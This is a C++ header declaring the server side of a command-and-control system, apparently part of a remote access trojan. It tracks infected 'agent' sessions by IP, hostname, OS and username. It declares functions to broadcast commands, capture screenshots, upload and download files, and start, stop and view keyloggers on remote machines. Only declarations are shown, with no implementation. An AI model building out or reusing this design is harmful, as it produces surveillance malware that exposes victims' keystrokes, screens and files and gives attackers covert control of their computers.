#ifndef SERVER_NETWORK_HPP
#define SERVER_NETWORK_HPP

#include "../common/socket_common.h"
#include <vector>
#include <thread>
#include <mutex>
#include <string>
#include <chrono>
#include <unordered_map>

struct AgentSession {
    SocketType socket;
    std::string ip;
    bool is_alive;
    std::string hostname;
    std::string os;
    std::string username;
    std::chrono::steady_clock::time_point last_seen;
};

class C2Network {
public:
    C2Network();
    ~C2Network();
    bool start_server(int port);
    void stop_server();
    void broadcast_command(const std::string& cmd);
    void send_command_to(int index, const std::string& cmd);
    void request_screenshot(int index);
    bool send_file_to(int index, const std::string& local_path, const std::string& remote_path);
    bool request_file_from(int index, const std::string& remote_path, const std::string& local_path);
    
    std::vector<AgentSession> get_sessions();
    void remove_session(int index);

    void send_keylog_start(int index);
    void send_keylog_stop(int index);
    void send_keylog_view(int index);

private:
    SocketType server_socket;
    bool is_running;
    std::thread accept_thread;
    void accept_loop();
    std::vector<AgentSession> sessions;
    std::mutex session_mutex;
    std::unordered_map<SocketType, std::string> pending_downloads;
    void handle_agent(SocketType agent_socket, std::string agent_ip);
    void load_sessions();
    void save_sessions();
    std::string encode_transfer(const std::string& path, const std::string& data);
    bool decode_transfer(const std::string& payload, std::string& path, std::string& data);
};

#endif